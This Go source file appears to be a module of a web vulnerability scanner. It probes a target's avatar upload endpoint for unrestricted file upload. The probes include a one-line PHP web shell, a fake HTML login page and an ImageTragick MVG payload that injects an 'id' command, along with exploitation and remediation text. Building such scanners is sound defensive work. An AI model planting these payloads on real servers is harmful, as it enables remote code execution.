package semiautomated

import (
	"bytes"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"strings"

	"github.com/jshultz00/omniscan/internal/scanner"
)

func init() { scanner.Register(&fileUploadModule{}) }

type fileUploadModule struct{}

func (m *fileUploadModule) ID() string                { return "CWE-434" }
func (m *fileUploadModule) Name() string              { return "Unrestricted Upload of File with Dangerous Type" }
func (m *fileUploadModule) OWASP() string             { return "A03 Injection" }
func (m *fileUploadModule) Tier() scanner.Tier        { return scanner.TierSemiAutomated }
func (m *fileUploadModule) Severity() scanner.Severity { return scanner.SeverityHigh }
func (m *fileUploadModule) Description() string {
	return "When a file upload endpoint does not validate file type, extension, or content, an attacker can upload server-side scripts (.php, .py), HTML files for phishing, or exploit-payload files (ImageMagick MVG/SVG for ImageTragick). Successful upload may allow remote code execution."
}
func (m *fileUploadModule) Exploitation() string {
	return "Upload a file named shell.php containing <?php system($_GET['cmd']); ?>. If the server stores and serves it from a web-accessible path, navigate to /uploads/shell.php?cmd=id to execute arbitrary commands. For ImageTragick, upload an SVG/MVG file containing a delegate command."
}
func (m *fileUploadModule) Remediation() string {
	return "Validate uploaded file content using magic bytes (not just the extension). Allowlist permitted MIME types. Store uploads outside the webroot or serve them through a separate domain with Content-Disposition: attachment. Disable script execution in upload directories."
}

func (m *fileUploadModule) Run(ctx *scanner.Context) (*scanner.Finding, error) {
	var evidence []scanner.Evidence

	uploadURL := ctx.Target + "/avatar"

	type probe struct {
		label    string
		filename string
		content  string
		ct       string
	}
	probes := []probe{
		{
			label:    "PHP webshell upload attempt",
			filename: "shell.php",
			content:  "<?php system($_GET['cmd']); ?>",
			ct:       "application/x-php",
		},
		{
			label:    "HTML phishing page upload attempt",
			filename: "login.html",
			content:  "<html><body><form>Fake login form</form></body></html>",
			ct:       "text/html",
		},
		{
			label:    "ImageTragick MVG payload (CVE-2016-3714)",
			filename: "exploit.mvg",
			content:  "push graphic-context\nviewbox 0 0 640 480\nfill 'url(https://127.0.0.1/x\"|id; echo \")'",
			ct:       "image/x-mgk",
		},
	}

	for _, p := range probes {
		var buf bytes.Buffer
		w := multipart.NewWriter(&buf)
		part, err := w.CreateFormFile("avatar", p.filename)
		if err != nil {
			continue
		}
		part.Write([]byte(p.content))
		w.Close()

		req, _ := http.NewRequest("POST", uploadURL, &buf)
		req.Header.Set("Content-Type", w.FormDataContentType())

		// Copy session cookies
		for _, c := range ctx.Client.Jar.Cookies(req.URL) {
			req.AddCookie(c)
		}

		resp, err := ctx.Client.Do(req)
		if err != nil {
			evidence = append(evidence, scanner.Evidence{Label: p.label, Note: "request failed: " + err.Error()})
			continue
		}
		body, _ := io.ReadAll(io.LimitReader(resp.Body, 16*1024))
		resp.Body.Close()

		loc := resp.Header.Get("Location")
		bodyStr := string(body)
		bodyLower := strings.ToLower(bodyStr)

		accepted := (resp.StatusCode == 200 && !strings.Contains(bodyLower, "error") && !strings.Contains(bodyLower, "invalid")) ||
			(resp.StatusCode == 302 && !strings.Contains(loc, "error"))

		evidence = append(evidence, scanner.Evidence{
			Label:    p.label,
			Request:  fmt.Sprintf("POST %s\nContent-Type: multipart/form-data\nFilename: %s (%s)", uploadURL, p.filename, p.ct),
			Response: fmt.Sprintf("HTTP %d Location: %s\n\n%s", resp.StatusCode, loc, truncate(bodyStr, 600)),
			Note:     fmt.Sprintf("Upload appears %s (status %d)", map[bool]string{true: "ACCEPTED", false: "rejected"}[accepted], resp.StatusCode),
		})
	}

	return &scanner.Finding{
		Status:   scanner.StatusNeedsReview,
		Evidence: evidence,
		ConfirmationPrompt: "Review the upload responses above. Were any of the dangerous file types accepted (PHP, HTML, or MVG)? If accepted, was the file accessible at a web-reachable URL afterward?",
	}, nil
}
